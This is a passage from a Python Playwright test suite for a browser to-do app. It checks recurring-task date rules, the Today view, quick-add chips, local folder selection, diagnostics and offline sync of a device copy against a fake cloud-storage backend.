        ("daily, catch up", "2026-10-15", "2026-10-16", "daily, overdue, catch up → next after old due"),
        ("every 3 days, after done", "2026-10-10", "2026-10-23", "every 3 days after done → from completion"),
        ("weekdays", "2026-10-23", "2026-10-26", "weekdays: Fri → Mon"),
        ("weekly on mon, thu", "2026-10-22", "2026-10-26", "weekly on mon, thu: Thu → Mon"),
        ("weekly", "2026-10-19", "2026-10-26", "weekly (due's weekday)"),
        ("every 2 weeks on mon", "2026-10-19", "2026-11-02", "every 2 weeks on mon keeps the fortnight"),
        ("monthly on day 31", "2026-10-31", "2026-11-30", "monthly on day 31 → 30 Nov"),
        ("monthly on day 31", "2026-11-30", "2026-12-31", "…then back to the 31st in Dec"),
        ("monthly on last day", "2027-01-31", "2027-02-28", "monthly on last day → 28 Feb"),
        ("yearly", "2028-02-29", "2029-02-28", "yearly from a leap day"),
        ("every 2 months on day 15", "2026-10-15", "2026-12-15", "every 2 months on day 15"),
        ("Weekly On Monday, Thursday, Keep Copies", "2026-10-19", "2026-10-22", "case-insensitive, full day names, suffix"),
    ]
    for phrase, due, want, label in cases:
        got = page.evaluate("([p, d, t]) => { const r = __todo.parseRepeat(p); return r ? __todo.nextDue(r, d, t) : 'UNPARSED'; }", [phrase, due, T])
        check(f"next date: {label}", got == want, f"{phrase!r} due {due} → {got}, want {want}")
    for bad in ["every blue moon", "daily, catch up, after done", "weekly on funday", "monthly on day 32", ""]:
        check(f"rejects {bad!r}", page.evaluate("p => __todo.parseRepeat(p) === null", bad))
    flags = page.evaluate("() => { const r = __todo.parseRepeat('weekly on fri, keep copies, after done'); return [r.keep, r.mode]; }")
    check("suffixes parsed: keep copies + after done", flags == [True, "afterdone"], flags)

    f = lambda name: page.evaluate(f"() => __fget('{name}')?.text ?? null")
    fm = lambda name, key: page.evaluate(f"() => {{ const t = __todo.all().find(x => (x.file === '{name}' || x.file.endsWith('/{name}'))); return t ? t['{key}'] : null; }}")
    today = page.evaluate("() => { const d = new Date(); return d.getFullYear()+'-'+String(d.getMonth()+1).padStart(2,'0')+'-'+String(d.getDate()).padStart(2,'0'); }")

    # --- Recycle: same file, next date, everything unchecked, nothing logged ---
    page.evaluate("""() => { const t = __todo.all().find(x => (x.file === 'collect-rent.md' || x.file.endsWith('/collect-rent.md')));
        t.body = t.body.replace('- [ ] Unit A', '- [x] Unit A'); __todo.render(); }""")
    rent_due = fm("collect-rent.md", "due")
    want_next = page.evaluate("d => __todo.nextDue(__todo.parseRepeat('monthly on day ' + Number(d.slice(8))), d)", rent_due)
    check("↻ shows on recurring rows", row(page, "Collect rent").locator(".rep-ico").count() == 1)
    row(page, "Collect rent").locator(".ck").click()
    page.wait_for_timeout(300)
    txt = f("collect-rent.md")
    check("Recycle: same file moves to the next date", fm("collect-rent.md", "due") == want_next and f"due: {want_next}" in txt, (rent_due, want_next, txt[:200]))
    check("Recycle: stays open, checklist reset, nothing logged", "status: open" in txt and "- [x]" not in txt and "completed:" not in txt and "Done " not in txt, txt[-160:])
    check("Recycle: Undo bar shows the next date", "next:" in page.inner_text("#undo-msg"), page.inner_text("#undo-msg"))
    page.click("#undo-btn")
    page.wait_for_timeout(300)
    check("Recycle: Undo restores date and checkmarks", fm("collect-rent.md", "due") == rent_due and "- [x] Unit A" in f("collect-rent.md"))

    # --- Copy: original completed (dialog like any task), copy carries the series ---
    page.click("#list-name")
    page.locator("#modal .pick .go", has_text="School").click()
    page.wait_for_timeout(200)
    wr_due = fm("weekly-review.md", "due")
    nxt = page.evaluate("d => __todo.nextDue(__todo.parseRepeat('weekly, keep copies'), d)", wr_due)
    copy_name = f"weekly-review-{nxt.replace('-', '')}.md"
    row(page, "Weekly review").locator(".ck").click()
    page.wait_for_selector("#modal-bg.on")
    check("Copy: open checklist lines → the regular Check all / only dialog", "unchecked checklist item" in page.inner_text("#modal"))
    page.click("#modal button:has-text('Check only this')")
    page.wait_for_timeout(400)
    orig, copy = f("weekly-review.md"), f(copy_name)
    check("Copy: original is done, dated, and no longer repeats", "status: done" in orig and f"completed: {today}" in orig and "repeat:" not in orig and "series: t-s20" in orig, orig[:260])
    check(f"Copy: copy named <slug>-YYYYMMDD ({copy_name}) with the next date", copy is not None and f"due: {nxt}" in copy, copy and copy[:260])
    check("Copy: copy repeats, shares series, new id, all unchecked", copy and "repeat: weekly, keep copies" in copy and "series: t-s20" in copy
          and "id: t-s20\n" not in copy and "- [x]" not in copy and "status: open" in copy)
    page.click("#undo-btn")
    page.wait_for_timeout(400)
    check("Copy: Undo removes the copy and restores the original", f(copy_name) is None and "repeat: weekly, keep copies" in f("weekly-review.md") and "status: open" in f("weekly-review.md"))

    # --- Copy with subtasks: fresh copies of the subtasks ---
    page.evaluate("""async () => { const t = __todo.all().find(x => (x.file === 'weekly-review.md' || x.file.endsWith('/weekly-review.md'))); t.body = ''; t.repeat = 'weekly, keep copies'; await __todo.saveTask(t);
        const S = __todo.S; const sub = { file:'', version:null, id:'t-sub-wr', title:'Review calendar', status:'done', prefix:'', list:'School', collections:[], parent:'t-s20',
          order:1, due:'', repeat:'', series:'', completed:'2026-10-01', demoted_into:'', body:'', extra:{}, unknown:[], isNew:true };
        S.tasks.set(sub.id, sub); await __todo.saveTask(sub); __todo.render(); }""")
    row(page, "Weekly review").locator(".ck").click()
    page.wait_for_timeout(500)
    subs = page.evaluate("""() => { const c = __todo.all().find(x => x.repeat && x.series === 't-s20' && x.id !== 't-s20');
        return c ? __todo.all().filter(x => x.parent === c.id).map(x => [x.title, x.status, x.file]) : null; }""")
    check("Copy: the copy gets fresh, unchecked copies of its subtasks", subs and len(subs) == 1 and subs[0][0] == "Review calendar" and subs[0][1] == "open", subs)
    check("Copy: the original's subtask stays as it was", fm("review-calendar.md", "status") == "done")

    # --- editor: presets compose the phrase; untouched phrases are never rewritten ---
    page.click("#list-name")
    page.locator("#modal .pick .go", has_text="Rental").click()
    page.wait_for_timeout(200)
    row(page, "Replace HVAC filter").locator(".ttl").click()
    page.wait_for_selector("#drawer.open")
    page.wait_for_timeout(300)
    page.select_option("#f-rep", "weekly")
    page.select_option("#f-rep-mode", "copy")
    page.select_option("#f-rep-next", "catchup")
    hint = page.inner_text("#f-rep-hint")
    page.screenshot(path=str(SHOTS / "25-phone-editor-repeat.png"))
    page.click("#d-saveclose")
    page.wait_for_timeout(300)
    hv = f("hvac-filter.md")
    dow = page.evaluate("() => { const t = __todo.all().find(x => (x.file === 'hvac-filter.md' || x.file.endsWith('/hvac-filter.md'))); const [y,m,d] = t.due.split('-').map(Number); return ['sun','mon','tue','wed','thu','fri','sat'][new Date(y, m-1, d, 12).getDay()]; }")
    check("editor: Weekly + Copy + Catch up writes the phrase", f"repeat: weekly on {dow}, keep copies, catch up" in hv, hv[:260])
    check("editor: live hint shows the next date", "next after checking off" in hint, hint)
    page.evaluate("""async () => { const t = __todo.all().find(x => (x.file === 'collect-rent.md' || x.file.endsWith('/collect-rent.md'))); t.repeat = 'Monthly On Day 3,  after done'; await __todo.saveTask(t); __todo.render(); }""")
    row(page, "Collect rent").locator(".ttl").click()
    page.wait_for_selector("#drawer.open")
    page.wait_for_timeout(300)
    page.fill("#f-title", "Collect rent (renamed)")
    page.click("#d-saveclose")
    page.wait_for_timeout(300)
    check("editor: a hand-typed phrase is kept exactly when Repeat isn't touched", "repeat: Monthly On Day 3,  after done" in f("collect-rent.md"), f("collect-rent.md")[:260])

    # --- unknown phrase: ⚠, normal check-off ---
    page.evaluate("""async () => { const t = __todo.all().find(x => (x.file === 'tenant-lease-renewal.md' || x.file.endsWith('/tenant-lease-renewal.md'))); t.repeat = 'every blue moon'; t.unknown = ['repeat: every blue moon']; await __todo.saveTask(t); __todo.render(); }""")
    check("unknown phrase → ⚠ on the row, no ↻", row(page, "Tenant lease renewal").locator(".wflag").count() == 1 and row(page, "Tenant lease renewal").locator(".rep-ico").count() == 0)
    check("data format 6 (R3-1) is this build's format", page.evaluate("__todo.DATA_FORMAT") == 6)
    tips = page.evaluate("() => [document.querySelector('label:has(#f-rep-next)').title, ...[...document.querySelectorAll('#f-rep-next option')].map(o => o.title)]")
    check("R2-16: 'Next date' has a tooltip explaining all three, and each choice its own",
          all(w in tips[0] for w in ["Skip missed", "Catch up", "From completion"]) and tips[1].startswith("Skip missed") and tips[2].startswith("Catch up") and tips[3].startswith("From completion"), tips)
    check("recurring: no page errors", not errors, errors[:3])
    ctx.close()


def test_today(browser):
    print("\n[15] Today view (R2-2)")
    ctx, page, errors = new_page(browser, phone=True, init=ls_init(**{"todo.source": "demo", "todo.list": "Home", "todo.textSize": "125"}))
    page.goto(APP)
    page.wait_for_selector(".row")
    D = lambda n: page.evaluate("n => { const d = new Date(); d.setDate(d.getDate() + n); return d.getFullYear()+'-'+String(d.getMonth()+1).padStart(2,'0')+'-'+String(d.getDate()).padStart(2,'0'); }", n)
    # Lay out dates: open tasks get A..G, the rest are pushed far into the past (lots of overdue rows → a scrollable page)
    plan = {"A": -3, "B": -1, "C": 0, "D": 1, "E": 3, "F": 10, "G": 20}
    names = page.evaluate("""async (plan) => { const offs = Object.values(plan);
        const iso = n => { const d = new Date(); d.setDate(d.getDate() + n); return d.getFullYear()+'-'+String(d.getMonth()+1).padStart(2,'0')+'-'+String(d.getDate()).padStart(2,'0'); };
        const ts = __todo.all().filter(t => t.status === 'open' || t.status === 'active');
        const out = {}; let i = 0;
        for (const t of ts){ if (i < offs.length){ t.due = iso(offs[i]); out[Object.keys(plan)[i]] = t.title; } else if (i === offs.length){ t.due = ''; t.repeat = ''; out.U = t.title; } else t.due = iso(-30 - i);
          i++; await __todo.saveTask(t); }
        __todo.render(); return out; }""", plan)
    check("test setup: enough open demo tasks", len(names) == 8 and page.evaluate("__todo.all().filter(t => t.status === 'open' || t.status === 'active').length") > 12, names)
    page.click("#list-name")
    check("folder picker says 'Today (all folders)'", page.locator("#modal .pick .go", has_text="Today (all folders)").count() == 1)
    page.locator("#modal .pick .go", has_text="Today (all folders)").click()
    page.wait_for_timeout(150)
    check("header reads 'Today'", page.inner_text("#list-label").strip() == "Today", page.inner_text("#list-label"))
    heads = page.locator(".group-head").all_inner_texts()
    check("order: Upcoming · Today · Overdue, with counts", len(heads) == 3 and heads[0].strip().lower().startswith("▸ upcoming · 4") and heads[1].strip().lower() == "today · 1" and heads[2].strip().lower().startswith("▸ overdue"), heads)
    titles = lambda: page.locator("#rows .row .ttl").all_inner_texts()
    check("starts with Upcoming and Overdue collapsed (only today's task shows)", [x.strip() for x in titles()] == [names["C"]], titles())
    check("no list name on rows", page.locator("#rows .row .chip").count() == 0)
    rc = row(page, names["C"])
    check("R2-29: phone rows have no ↑ ● ↓; a green date (M/D) next to ⋮ instead", rc.locator(".qbtn").count() == 0 and rc.locator(".row-date.due-today .row-md").inner_text().strip() == f"{int(D(0)[5:7])}/{int(D(0)[8:])}", rc.locator(".act").inner_text())
    check("undated tasks are hidden", names["U"] not in titles())

    # expand Overdue: most recent first
    page.locator("[data-tday=over]").click(); page.wait_for_timeout(100)
    tl = [x.strip() for x in titles()]
    check("Overdue: most recent first (yesterday right below Today)", tl[0] == names["C"] and tl[1] == names["B"] and tl[2] == names["A"], tl[:4])
    check("R2-29: overdue rows: a red date, no arrows on the phone", row(page, names["A"]).locator(".row-date.due-over").count() == 1 and row(page, names["A"]).locator(".qbtn").count() == 0)

    # expand Upcoming while scrolled: Today keeps its place
    page.evaluate("() => { const h = document.querySelector('#tday-today'); const sc = document.querySelector('#scroller'); sc.scrollTop = Math.max(0, h.offsetTop - 300); }")
    page.wait_for_timeout(100)
    y0 = page.evaluate("() => document.querySelector('#tday-today').getBoundingClientRect().top")
    page.locator("[data-tday=up]").click(); page.wait_for_timeout(150)
    y1 = page.evaluate("() => document.querySelector('#tday-today').getBoundingClientRect().top")
    check("expanding Upcoming keeps Today where it was on screen", abs(y1 - y0) <= 2, (y0, y1))
    tl = [x.strip() for x in titles()]
    check("Upcoming: furthest first, tomorrow right above Today", tl[:3] == [names["E"], names["D"], names["C"]], tl[:4])
    later = page.locator(".tday-later")
    check("'+ 2 later' is the top row of Upcoming", later.count() == 1 and later.inner_text().startswith("+ 2 later"), later.all_inner_texts())
    check("R2-29: upcoming rows: a blue date", row(page, names["E"]).locator(".row-date.due-later").count() == 1)
    later.scroll_into_view_if_needed(); page.wait_for_timeout(100)   # Playwright scrolls before clicking; measure after that
    y0 = page.evaluate("() => document.querySelector('#tday-today').getBoundingClientRect().top")
    later.click(); page.wait_for_timeout(150)
    y1 = page.evaluate("() => document.querySelector('#tday-today').getBoundingClientRect().top")
    tl = [x.strip() for x in titles()]
    check("'+ later' reveals the later tasks above, furthest first", tl[:4] == [names["G"], names["F"], names["E"], names["D"]] and page.locator(".tday-later").count() == 0, tl[:5])
    check("revealing later tasks keeps Today in place", abs(y1 - y0) <= 2, (y0, y1))
    page.screenshot(path=str(SHOTS / "26-phone-today-expanded.png"))

    fm = lambda title, key: page.evaluate("([ti, k]) => __todo.all().find(x => x.title === ti)[k]", [title, key])
    ftxt = lambda title: page.evaluate("ti => { const t = __todo.all().find(x => x.title === ti); return __todo.S.store.files.get(t.file).text; }", title)
    # R2-29: the date popup's ↑ on today's task (the phone has no arrows in the rows)
    row(page, names["C"]).locator(".row-date").click(); page.wait_for_selector("#modal .sh-opt")
    date_choice(page, "1 day later"); page.wait_for_timeout(400)
    check("↑: due moves one day later (tomorrow) in the file", f"due: {D(1)}" in ftxt(names["C"]), ftxt(names["C"])[:200])
    check("↑: row moves into Upcoming; Today shows the empty hint", page.locator(".group-head").nth(1).inner_text().strip().lower() == "today · 0" and page.locator(".empty-hint", has_text="Nothing for today").count() == 1)
    check("Undo bar offered", page.locator("#undo.on").count() == 1 and names["C"] in page.inner_text("#undo-msg"), page.inner_text("#undo-msg"))
    page.click("#undo-btn"); page.wait_for_timeout(250)
    check("Undo puts it back on today", fm(names["C"], "due") == D(0) and f"due: {D(0)}" in ftxt(names["C"]))
    # +1 week counts from the due date (not from today); Undo goes back
    da = fm(names["A"], "due")
    import datetime as _dt
    plus7 = (_dt.date.fromisoformat(da) + _dt.timedelta(days=7)).isoformat()
    row(page, names["A"]).locator(".row-date").click(); date_choice(page, "+1 week"); page.wait_for_timeout(400)
    check("+1 week: the date moves a week later from its due date (not from today), saved", fm(names["A"], "due") == plus7 and f"due: {plus7}" in ftxt(names["A"]), (da, fm(names["A"], "due")))
    page.click("#undo-btn"); page.wait_for_timeout(300)
    check("…Undo goes back to the date before", fm(names["A"], "due") == da and f"due: {da}" in ftxt(names["A"]), fm(names["A"], "due"))
    # ● on an overdue task
    row(page, names["A"]).locator(".row-date").click(); date_choice(page, "Today"); page.wait_for_timeout(300)
    check("● on an overdue row: due = today", fm(names["A"], "due") == D(0) and f"due: {D(0)}" in ftxt(names["A"]))
    check("…and it shows under Today now", page.locator(".group-head").nth(1).inner_text().strip().lower() == "today · 2")
    # ⋯ → Change due date…
    row(page, names["B"]).locator(".row-more").click()
    page.locator("#pop button", has_text="Change due date").click(); page.wait_for_selector("#modal .sh-opt")
    date_pick(page, D(5)); page.wait_for_timeout(300)
    check("⋯ → Change due date… sets a picked date", fm(names["B"], "due") == D(5), fm(names["B"], "due"))
    page.locator(f"#rows .row .ttl", has_text=names["E"]).first.locator("xpath=ancestor::div[contains(@class,'row ')][1]").locator(".row-more").click()
    page.locator("#pop button", has_text="Change due date").click(); page.wait_for_selector("#modal .sh-opt")
    date_choice(page, "Tomorrow"); page.wait_for_timeout(300)
    check("Change due date… → Tomorrow", fm(names["E"], "due") == D(1))

    # recurring: ↻ shown, the button moves only this occurrence
    page.evaluate("""async ti => { const t = __todo.all().find(x => x.title === ti); t.repeat = 'weekly'; await __todo.saveTask(t); __todo.render(); }""", names["D"])
    rd = row(page, names["D"])
    check("recurring rows show ↻ in the Today view", rd.locator(".rep-ico").count() == 1)
    rd.locator(".row-date").click(); date_choice(page, "Today"); page.wait_for_timeout(300)
    check("recurring: ● moves only due, repeat stays", fm(names["D"], "due") == D(0) and "repeat: weekly" in ftxt(names["D"]) and fm(names["D"], "status") == "open")

    # fit at 175 %: the date, folder and ⋮ stay on screen, title column keeps some room
    page.evaluate("() => { document.documentElement.style.setProperty('--z', '1.75'); __todo.render(); }")
    page.wait_for_timeout(150)
    vw = page.evaluate("innerWidth")
    over_row = page.locator("#rows .row", has=page.locator(".row-date.due-over")).first
    boxes = over_row.locator(".row-date, .row-folder, .row-more").evaluate_all("els => els.map(e => { const r = e.getBoundingClientRect(); return [r.left, r.right]; })")
    pfx = over_row.locator(".pfx").evaluate("e => e.getBoundingClientRect().right")
    check("175 %: date + folder + ⋮ fit on screen with room for the title", all(r <= vw + 1 for _, r in boxes) and min(l for l, _ in boxes) - pfx >= 100, (vw, pfx, boxes))
    page.screenshot(path=str(SHOTS / "27-phone-today-175.png"))

    # --- R2-3: quick-add chips in the Today view ---
    page.evaluate("() => { document.documentElement.style.setProperty('--z', '1.25'); __todo.render(); }")
    first = page.evaluate("__todo.S.lists[0]")
    check("chips show in the Today view: first list + Today", page.locator("#qa-list").is_visible() and page.inner_text("#qa-list").startswith(first) and page.inner_text("#qa-date").startswith("Today"), (page.inner_text("#qa-list"), page.inner_text("#qa-date")))
    newt = lambda ti: page.evaluate("ti => { const t = __todo.all().find(x => x.title === ti); return t ? [t.list, (t.remind || []).join(), t.isNew ? null : __todo.S.store.files.get(t.file).text] : null; }", ti)
    page.fill("#qa", "QA today task"); page.press("#qa", "Enter"); page.wait_for_timeout(250)
    r = newt("QA today task")
    check("quick-add in Today: first list, a remind date (no due) today, shown under Today", r and r[0] == first and r[1] == D(0) and f"remind: {D(0)}\n" in r[2] and "\ndue:" not in r[2] and row(page, "QA today task").count() == 1, r)
    other = page.evaluate("__todo.S.lists[1]")
    page.click("#qa-list"); page.locator("#modal .pick .go", has_text=other).first.click(); page.wait_for_timeout(100)
    page.click("#qa-date"); page.locator("#modal .pick .go", has_text="Tomorrow").click(); page.wait_for_timeout(100)
    check("chips show the new choices", page.inner_text("#qa-list").startswith(other) and page.inner_text("#qa-date").startswith("Tmrw"), (page.inner_text("#qa-list"), page.inner_text("#qa-date")))
    page.fill("#qa", "QA tomorrow task"); page.press("#qa", "Enter"); page.wait_for_timeout(250)
    r = newt("QA tomorrow task")
    check("chosen list and date are used", r and r[0] == other and r[1] == D(1), r)
    check("toast says it went to Upcoming", "Upcoming" in page.inner_text("#toast"), page.inner_text("#toast"))
    check("the date sticks for the next add", page.inner_text("#qa-date").startswith("Tmrw"))
    page.click("#qa-date"); page.locator("#modal .pick .go", has_text="No date").click(); page.wait_for_timeout(100)
    page.fill("#qa", "QA undated task"); page.press("#qa", "Enter"); page.wait_for_timeout(250)
    r = newt("QA undated task")
    check("No date: saved without due:, toast says so", r and r[1] == "" and "\ndue:" not in r[2] and "\nremind:" not in r[2] and "no date" in page.inner_text("#toast"), (r, page.inner_text("#toast")))
    page.click("#qa-date"); page.fill("#qa-pick", D(4)); page.locator("#modal [data-a=set]").click(); page.wait_for_timeout(100)
    check("Pick a date… sets the chip", page.inner_text("#qa-date") != "Tmrw" and page.evaluate("__todo.QA.date") == D(4))
    page.screenshot(path=str(SHOTS / "28-phone-today-quickadd.png"))
    vw = page.evaluate("innerWidth")
    page.evaluate("() => { document.documentElement.style.setProperty('--z', '1.75'); __todo.render(); }")
    box = page.evaluate("() => ['#qa', '#qa-list', '#qa-date'].map(s => { const r = document.querySelector(s).getBoundingClientRect(); return [r.left, r.right]; })")
    check("175 %: input keeps over half the line, chips on screen", box[0][1] - box[0][0] > vw * 0.5 and box[2][1] <= vw + 1, (vw, box))
    page.evaluate("() => { document.documentElement.style.setProperty('--z', '1.25'); __todo.render(); }")
    # leave the Today view → chips hide, date resets; list remembered
    page.click("#list-name"); page.locator("#modal .pick .go", has_text=first).first.click(); page.wait_for_timeout(100)
    check("normal list view: no chips, old placeholder", page.locator("#qa-list").is_hidden() and page.locator("#qa-date").is_hidden() and first in page.get_attribute("#qa", "placeholder"))
    page.fill("#qa", "QA list-view task"); page.press("#qa", "Enter"); page.wait_for_timeout(250)
    r = newt("QA list-view task")
    check("quick-add in a list view: that list, no date (unchanged)", r and r[0] == first and r[1] == "", r)
    page.click("#list-name"); page.locator("#modal .pick .go", has_text="Today (all folders)").click(); page.wait_for_timeout(100)
    check("back in Today: date chip reset to Today, list chip remembered", page.inner_text("#qa-date").startswith("Today") and page.inner_text("#qa-list").startswith(other), (page.inner_text("#qa-list"), page.inner_text("#qa-date")))

    # new app start: view kept, sections collapsed again
    page.reload(); page.wait_for_selector("#tday-today")
    heads = page.locator(".group-head").all_inner_texts()
    check("reopens in the Today view (last used)", page.inner_text("#list-label").strip() == "Today")
    check("after a restart Upcoming and Overdue are collapsed again", heads[0].strip().startswith("▸") and heads[2].strip().startswith("▸"), heads)
    check("today: no page errors", not errors, errors[:3])
    ctx.close()


def test_local_folder(browser):
    print("\n[16] Default local task folder next to the build (R2-4)")
    ctx, page, errors = new_page(browser, init=ls_init(**{"todo.source": "demo"}))
    page.goto(APP)
    page.wait_for_selector(".row")
    cases = [
        ("file:///C:/Users/me/HTA/html-todo-app-2026-10-21b/app/index.html", "C:\\Users\\me\\HTA\\data"),
        ("file:///C:/My%20Apps/HTA/html-todo-app-2026-10-21b/app/", None),
        ("file:///C:/My%20Apps/HTA/html-todo-app-2026-10-21b/app/index.html", "C:\\My Apps\\HTA\\data"),
        ("file://server/share/HTA/html-todo-app-x/app/index.html", "\\\\server\\share\\HTA\\data"),
        ("https://gvd1024.github.io/html-todo-app/app/", None),
    ]
    for href, want in cases[:1] + cases[2:]:
        got = page.evaluate("h => __todo.suggestedLocalPath(h)", href)
        check(f"suggested path for {href}", got == want, f"{got!r}, want {want!r}")
    # stub the folder dialog with folders on the browser's private file system
    page.evaluate("""async () => {
        const root = await navigator.storage.getDirectory();
        const mk = async (name, files) => { try { await root.removeEntry(name, { recursive:true }); } catch {}
          const d = await root.getDirectoryHandle(name, { create:true });
          for (const f of files){ const w = await (await d.getFileHandle(f, { create:true })).createWritable(); await w.write(f.endsWith('.md') ? '---\\nid: t-1\\ntitle: One\\nstatus: open\\norder: 1\\n---\\n' : '<p>'); await w.close(); }
          return d; };
        window.__dirs = { data: await mk('data', []), build: await mk('html-todo-app-x', ['index.html']), misc: await mk('misc', []), tasks: await mk('work-tasks', ['one.md']) };
        window.showDirectoryPicker = async () => window.__dirs[window.__next]; }""")
    def pick(key):
        page.evaluate("k => { window.__next = k; __todo.pickLocalFolder(); }", key)
        page.wait_for_selector("#modal [data-a=pick]")
    pick("data")
    check("guide dialog over http: no path, no Copy button", page.locator("#lf-path").count() == 0 and page.locator("#modal [data-a=copy]").count() == 0)
    page.click("#modal [data-a=pick]"); page.wait_for_timeout(300)
    page.screenshot(path=str(SHOTS / "30-pc-empty-data-folder.png"))
    check("an empty folder named data opens without a question", page.evaluate("__todo.S.store && __todo.S.store.kind === 'local' && __todo.S.store.name === 'data'") and "Use this folder" not in page.inner_text("#modal"))
    pick("build")
    page.click("#modal [data-a=pick]"); page.wait_for_timeout(200)
    check("the build folder → 'looks like the app's own folder'", "app's own folder" in page.inner_text("#modal"), page.inner_text("#modal")[:120])
    page.click("#modal [data-a=again]"); page.wait_for_timeout(100)
    check("Choose another → back to the guide; store unchanged", page.locator("#modal [data-a=pick]").count() == 1 and page.evaluate("__todo.S.store.name") == "data")
    page.click("#modal [data-a=cancel]")
    pick("misc")
    page.click("#modal [data-a=pick]"); page.wait_for_timeout(200)
    check("an empty folder with another name → asks first", "no task files" in page.inner_text("#modal"), page.inner_text("#modal")[:120])
    page.click("#modal [data-a=use]"); page.wait_for_timeout(300)
    check("Use it anyway → opens it", page.evaluate("__todo.S.store.name") == "misc")
    pick("tasks")
    page.click("#modal [data-a=pick]"); page.wait_for_timeout(300)
    check("a folder with task files opens without a question, whatever its name", page.evaluate("__todo.S.store.name") == "work-tasks" and page.locator("#modal-bg.on").count() == 0)
    check("local folder: no page errors", not errors, errors[:3])
    ctx.close()
    # from disk: the guide shows the sibling path
    ctx, page, errors = new_page(browser, init=ls_init(**{"todo.source": "demo"}))
    page.goto((ROOT / "app" / "index.html").as_uri())
    page.wait_for_selector(".row")
    page.evaluate("() => __todo.pickLocalFolder()")
    page.wait_for_selector("#lf-path")
    want = str(ROOT.parent / "data")
    check("from disk: the guide shows <root>\\data next to the build folder", page.input_value("#lf-path") == want, (page.input_value("#lf-path"), want))
    check("from disk: Copy path button", page.locator("#modal [data-a=copy]").count() == 1)
    page.screenshot(path=str(SHOTS / "29-pc-local-folder-guide.png"))
    check("from disk: no page errors", not errors, errors[:3])
    ctx.close()


def test_diagnostics(browser):
    print("\n[17] Device diagnostics (R2-6)")
    ctx, page, errors = new_page(browser, phone=True, init=ls_init(**{"todo.source": "demo", "todo.list": "Home"}))
    page.goto(APP)
    page.wait_for_selector(".row")
    page.click("#app-menu")
    page.locator("#pop button", has_text="Settings").click()
    page.click("#modal [data-a=diag]")
    page.wait_for_selector("#diag-text")
    txt = page.input_value("#diag-text")
    for k in ['"decided"', '"pointerCoarse"', '"anyPointerFine"', '"screen"', '"inner"', '"installedApp"', '"userAgent"', "Recent loads"]:
        check(f"diagnostics include {k}", k in txt, txt[:200])
    check("diagnostics show this build and the phone decision", '"build": "%s"' % page.evaluate("__todo.BUILD") in txt and '"phone": true' in txt)
    check("the load is logged", " load: PHONE" in txt, txt[-300:])
    page.screenshot(path=str(SHOTS / "31-phone-diagnostics.png"))
    page.click("#modal [data-a=cancel]")
    page.reload(); page.wait_for_selector(".row")
    log = page.evaluate("JSON.parse(localStorage.getItem('todo.deviceLog'))")
    check("the log keeps earlier loads (2 after a reload)", len(log) == 2, log)
    check("diagnostics: no page errors", not errors, errors[:3])
    ctx.close()


def test_device_copy(browser):
    print("\n[18] Device copy: start from this device's copy, download only changes (R2-7 A)")
    fg = FakeGraph(FOLDER, dict(TEST_FILES))
    ctx, page, errors = new_page(browser, phone=True, init=TEST_AUTH + ls_init(**{
        "todo.source": "onedrive", "todo.folder": FOLDER, "todo.pollMs": 86400000, "todo.list": "Feedback", "todo.everSignedIn": True}))
    fg.install(page)
    n_files = len(TEST_FILES)
    title = lambda name: page.evaluate("f => __todo.all().find(t => t.file === f || t.file.endsWith('/' + f))?.title ?? null", name)
    def restart():
        page.reload(); page.wait_for_selector(".row"); page.wait_for_function("__todo.S.store && __todo.S.store.ready === true"); page.wait_for_timeout(150)

    page.goto(APP); page.wait_for_selector(".row"); page.wait_for_function("__todo.S.store.ready === true")
    check("first start downloads every file once", fg.downloads() == n_files, (fg.downloads(), n_files))
    check("the app runs on the device-copy layer", page.evaluate("__todo.S.store.cachedLayer === true && __todo.S.store.kind === 'onedrive'"))

    d0, f0 = fg.downloads(), fg.full_checks(); restart()
    check("second start downloads nothing", fg.downloads() == d0, (d0, fg.downloads()))
    check("…and doesn't re-read the folder (one change-feed call with the bookmark)", fg.full_checks() == f0, (f0, fg.full_checks()))
    check("…and shows the same tasks", title("board-view.md") == "Board View" and page.evaluate("__todo.all().length") == n_files - 1)

    fg.ext_edit("board-view.md", fg.files()["board-view.md"].replace("title: Board View", "title: Board View (edited elsewhere)"))
    fg.ext_delete("round-1.md")
    d0 = fg.downloads(); restart()
    check("edits made elsewhere while closed: only that file is downloaded", fg.downloads() - d0 == 1, fg.downloads() - d0)
    check("…the edit shows", title("board-view.md") == "Board View (edited elsewhere)", title("board-view.md"))
    check("…and a file deleted elsewhere is gone", title("round-1.md") is None)

    page.evaluate("async () => { const t = __todo.all().find(x => (x.file === 'access-from-android-phone.md' || x.file.endsWith('/access-from-android-phone.md'))); t.title = 'Saved here'; await __todo.saveTask(t); }")
    d0 = fg.downloads(); restart()
    check("our own save: kept in the copy, not downloaded again", fg.downloads() == d0 and title("access-from-android-phone.md") == "Saved here", (fg.downloads() - d0, title("access-from-android-phone.md")))

    fg.expire_before = fg.seq + 1
    f0, d0 = fg.full_checks(), fg.downloads(); restart()
    check("expired bookmark → one full re-check of the folder", fg.full_checks() == f0 + 1, (f0, fg.full_checks()))
    check("…but nothing is downloaded when the versions match", fg.downloads() == d0, fg.downloads() - d0)
    fg.expire_before = 0

    # start with no connection: the copy shows; when the connection is back, the app catches up
    offline = lambda route: route.abort()
    page.route("https://graph.microsoft.com/**", offline)
    page.reload(); page.wait_for_selector(".row"); page.wait_for_timeout(500)
    check("offline start: tasks show from the device copy", title("board-view.md") == "Board View (edited elsewhere)" and page.locator(".row").count() >= 2)
    check("…marked offline, with a toast", page.evaluate("__todo.S.offline === true") and "Offline" in page.inner_text("#toast"), page.inner_text("#toast"))
    page.unroute("https://graph.microsoft.com/**", offline)
    fg.ext_edit("desktop-app.md", "---\nid: t-x\ntitle: Back online\nstatus: open\nlist: Feedback\norder: 9\n---\n") if "desktop-app.md" in fg.files() else fg.ext_edit("board-view.md", fg.files()["board-view.md"].replace("Board View (edited elsewhere)", "Back online"))
    page.evaluate("() => __todo.poll(true)"); page.wait_for_timeout(600)
    page.evaluate("() => __todo.poll(true)"); page.wait_for_timeout(400)
    check("back online: the next check catches up", page.evaluate("__todo.S.offline === false && __todo.all().some(t => t.title === 'Back online')"))

    # Settings → Diagnostics → Clear device copy → everything is downloaded again
    page.click("#app-menu"); page.locator("#pop button", has_text="Settings").click(); page.click("#modal [data-a=diag]")
    check("diagnostics show the device copy", '"deviceCopy"' in page.input_value("#diag-text") and '"bookmark": true' in page.input_value("#diag-text"))
    d0 = fg.downloads()
    page.click("#modal [data-a=clearcopy]"); page.wait_for_timeout(1500); page.wait_for_selector(".row"); page.wait_for_function("__todo.S.store.ready === true")
    check("Clear device copy → the next start downloads everything again", fg.downloads() - d0 == len(fg.files()), (fg.downloads() - d0, len(fg.files())))
